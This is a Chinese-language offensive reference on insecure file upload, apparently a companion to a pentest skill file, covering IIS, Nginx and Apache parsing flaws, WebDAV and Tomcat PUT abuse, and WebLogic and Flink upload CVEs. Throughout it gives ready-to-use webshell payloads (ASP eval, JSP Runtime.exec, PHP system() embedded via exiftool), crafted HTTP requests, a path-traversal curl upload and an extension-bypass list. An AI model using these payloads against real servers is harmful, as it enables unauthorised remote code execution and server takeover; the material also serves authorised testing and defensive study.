# 不安全文件上传 — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含解析漏洞、PUT 方法攻击以及 CVE 案例研究。

---

## 1. Web 服务器解析漏洞

解析漏洞会使 Web 服务器将上传的文件作为代码执行，即使它们具有“安全”扩展名：

### IIS 解析

| 技术 | 示例 | 机制 |
|---|---|---|
| 目录解析 | 上传到 `x.asp/` 目录 | IIS 6 将 `.asp` 目录中的文件视为 ASP |
| 分号截断 | `shell.asp;.jpg` | IIS 6 在 `;` 处截断 → 作为 ASP 执行 |
| Unicode 空格 | `shell.asp%20` | IIS 忽略末尾的编码空格 |

### Nginx 解析（CGI 配置错误）

```text
# Upload: avatar.jpg (containing PHP code in EXIF or appended)
# Access: /uploads/avatar.jpg/.php
# Or: /uploads/avatar.jpg%00.php (null byte, older versions)
```

由 php.ini 中的 `cgi.fix_pathinfo=1` 加上错误的 Nginx `location` 配置导致。

### Apache 解析

| 技术 | 示例 | 机制 |
|---|---|---|
| 多扩展名 | `shell.php.jpg` | 若配置了 `AddHandler php-script .php`，Apache 会处理文件名中任意位置的 `.php` |
| 换行绕过（CVE-2017-15715） | `shell.php\n` (`0x0A`) | `<FilesMatch>` 正则使用 `$`，它会在 `\n` 之前匹配 |
| `.htaccess` 上传 | 上传 `.htaccess`，内容为 `AddType application/x-httpd-php .jpg` | 所有 `.jpg` 文件都作为 PHP 执行 |

### 利用流程

```
1. Upload file with parsing-vulnerable name: shell.php.jpg
2. Server stores it (passes extension validation for "jpg")
3. Access the file URL
4. Web server parses it as PHP due to parsing vulnerability → RCE
```

---

## 2. PUT 方法利用

### IIS PUT + COPY/MOVE

启用了 WebDAV 且具有写权限的 IIS 允许通过 PUT 上传，然后重命名：

```bash
# Step 1: PUT a text file (allowed)
PUT /test.txt HTTP/1.1
Content-Type: text/plain

<%eval request("cmd")%>

# Step 2: COPY/MOVE to .asp extension
COPY /test.txt HTTP/1.1
Destination: /shell.asp

# Step 3: Access shell
GET /shell.asp?cmd=whoami
```

### Tomcat PUT（CVE-2017-12615）

当 Tomcat 的 `readonly` 参数为 `false`（位于 `web.xml` 中）时：

```bash
# Direct PUT is blocked for .jsp
PUT /shell.jsp HTTP/1.1
→ 403 Forbidden

# Bypass with trailing slash:
PUT /shell.jsp/ HTTP/1.1
Content-Type: application/octet-stream

<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>
→ 201 Created

# Or Windows-style:
PUT /shell.jsp::$DATA HTTP/1.1
```

---

## 3. CVE 案例：WebLogic 任意文件上传（CVE-2018-2894）

WebLogic 的 Web Service Test Page 允许未经身份验证的文件上传：

```
# Endpoint (when test page is enabled):
/ws_utc/config.do
# Or: /ws_utc/resources/setting/keystore

# Upload JSP webshell as a "keystore" file
# The file is stored in a web-accessible path
# Access: /ws_utc/css/config/keystore/TIMESTAMP_FILENAME.jsp
```

---

## 4. CVE 案例：Apache Flink 文件上传（CVE-2020-17518）

Flink 的 REST API 允许上传文件名中包含路径遍历的 JAR：

```bash
# Upload with crafted filename containing path traversal:
curl -X POST http://TARGET:8081/jars/upload \
  -F 'jarfile=@shell.jar;filename=../../../../../../tmp/shell.jar'
```

---

## 5. 文件上传 + 解析漏洞链

最可靠的上传转 RCE 链会同时结合两者：

```
1. Upload: image with PHP code embedded (e.g., in EXIF Comment)
   exiftool -Comment='<?php system($_GET["c"]); ?>' photo.jpg

2. Exploit parsing vulnerability to execute as PHP:
   - Nginx: /uploads/photo.jpg/.php
   - Apache: rename to photo.php.jpg
   - IIS: upload to x.asp/ directory

3. Access with command parameter:
   GET /uploads/photo.jpg/.php?c=id
```

---

## 6. 扩展名绕过参考

```text
# PHP alternatives:
.php  .php3  .php4  .php5  .phtml  .pht  .phps  .phar

# ASP alternatives:
.asp  .aspx  .asa  .cer  .cdx  .ashx  .asmx

# JSP alternatives:
.jsp  .jspx  .jsw  .jsv  .jspf

# Case variations:
.pHp  .PhP  .PHP  .Asp  .aSp

# Double extensions:
.php.jpg  .php.png  .php.txt  .asp;.jpg

# Null byte (legacy):
.php%00.jpg  .php\x00.jpg
```
